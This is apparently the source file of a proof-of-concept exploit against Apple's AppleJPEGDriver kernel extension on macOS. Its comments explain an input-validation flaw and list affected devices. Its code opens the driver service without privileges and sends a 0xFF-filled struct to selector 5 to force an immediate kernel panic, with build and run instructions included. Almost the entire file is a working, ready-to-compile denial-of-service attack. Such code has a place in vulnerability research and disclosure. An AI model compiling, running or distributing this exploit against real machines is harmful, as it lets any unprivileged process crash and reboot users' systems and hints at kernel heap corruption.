/*
 * v047_deterministic_poc.m — AppleJPEGDriver Kernel Panic PoC
 *
 * DETERMINISTIC: compile, run, instant kernel panic. Every time.
 *
 * Vulnerability: AppleJPEGDriver (v7.7.9) startEncoderExt (selector 5)
 * does not validate the input struct fields before using them to size
 * a kernel heap allocation. A 4096-byte struct filled with 0xFF causes
 * vector::resize(0x3FFFFFFF) which returns NULL, followed by a write
 * through the NULL pointer → kernel data abort.
 *
 * Additionally, moderate-sized inputs trigger OOB heap writes in
 * kalloc.6144, kalloc.32768, and kalloc.64 (confirmed via GZAlloc
 * probabilistic detection across 6 panics on 2 devices).
 *
 * Requirements: NONE. No entitlements, no elevated privileges, no SIP
 * disable. Any unprivileged process (UID 501) can trigger this.
 *
 * Affected: ALL Apple Silicon — AppleJPEGDriver ships on every device.
 * iPhone 16 Pro shares identical t8140 silicon with MacBook Neo.
 *
 * Confirmed on:
 *   - MacBook Neo #1 (Mac17,5, A18 Pro t8140) macOS 26.4.1 (25E253)
 *   - MacBook Neo #2 (Mac17,5, A18 Pro t8140) macOS 26.4.1 (25E253)
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_poc v047_deterministic_poc.m
 *
 * Usage:
 *   ./v047_poc          # WILL KERNEL PANIC — machine reboots instantly
 *
 * CVE: (not yet assigned)
 * CVSS: 8.4+ (local, no privs, no UI, availability+integrity+confidentiality)
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    printf("V-047: AppleJPEGDriver Deterministic Kernel Panic PoC\n");
    printf("======================================================\n");
    printf("Target: AppleJPEGDriver v7.7.9 (com.apple.driver.AppleJPEGDriver)\n");
    printf("Method: startEncoderExt (selector 5), 4096-byte input\n");
    printf("Impact: Instant kernel panic, forced reboot\n");
    printf("Privs:  NONE required (UID %d)\n\n", getuid());

    /* Step 1: Open AppleJPEGDriver — no entitlements needed */
    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) {
        printf("[FAIL] AppleJPEGDriver service not found\n");
        return 1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        printf("[FAIL] IOServiceOpen: 0x%08x\n", kr);
        return 1;
    }
    printf("[+] AppleJPEGDriver opened (no entitlements)\n");

    /* Step 2: Prepare the crash input
     *
     * A 4096-byte struct (sizeof(_AppleJPEGDriverIOStructExt)) filled
     * with 0xFF. The critical field at offset 0x7C (uint32) becomes
     * 0xFFFFFFFF, which the driver uses to compute:
     *   vector::resize(0xFFFFFFFF >> 2) = vector::resize(0x3FFFFFFF)
     *
     * The kernel allocator returns NULL for this ~1GB allocation.
     * The driver does NOT check for NULL and writes through it:
     *   str wzr, [x0], #4  where x0 = 0x0 → KERNEL PANIC
     *
     * ESR: 0x96000046 (data abort, translation fault level 2)
     * FAR: 0x0000000000000000
     */
    uint8_t input[4096];
    memset(input, 0xFF, sizeof(input));

    uint8_t output[4096] = {0};
    size_t output_size = sizeof(output);

    printf("[!] Sending crash payload to selector 5 (startEncoderExt)...\n");
    printf("[!] >>> KERNEL WILL PANIC NOW <<<\n\n");

    /* Step 3: Trigger the panic */
    kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                   output, &output_size);

    /* If we reach here, the panic did not occur (should not happen) */
    printf("[?] Unexpected return: 0x%08x (kernel should have panicked)\n", kr);
    IOServiceClose(conn);
    return 0;
}
